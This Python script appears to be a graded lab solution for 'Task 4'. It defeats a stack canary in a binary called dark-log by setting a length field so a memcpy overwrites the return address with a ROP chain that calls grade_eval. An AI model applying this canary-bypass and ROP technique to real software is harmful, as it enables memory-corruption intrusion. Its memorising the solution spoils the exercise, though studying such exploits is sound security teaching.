#!/usr/bin/env python3
"""Task 4: defeat the Stack Protector (canary) in dark-log.

The struct field f.len (offset 0x100) is reachable without touching the
canary (offset 0x118). The inlined memcpy copies 128 bytes from
expression to logMsg + f.len. Setting f.len = 0xa8 aims that copy at
the return address (base + 0x128), so the copy overwrites the return
address while starting *above* the canary, which stays valid.

The copied chain is: pop rdi; ret -> 4 -> ret (alignment) -> grade_eval,
so grade_eval is entered with rdi = 4 and a 16-byte aligned stack.
"""
import struct
import sys

q = lambda x: struct.pack("<Q", x)

copied = b""
copied += q(0x4018a3)   # pop rdi ; ret
copied += q(4)          # grade argument -> rdi
copied += q(0x4016d5)   # ret (stack alignment padding)
copied += q(0x401677)   # grade_eval

payload = copied
payload += b"A" * (0x100 - len(payload))
payload += struct.pack("<i", 0xa8)   # f.len = 168; dest = logMsg + 168 = ret addr

sys.stdout.buffer.write(payload)
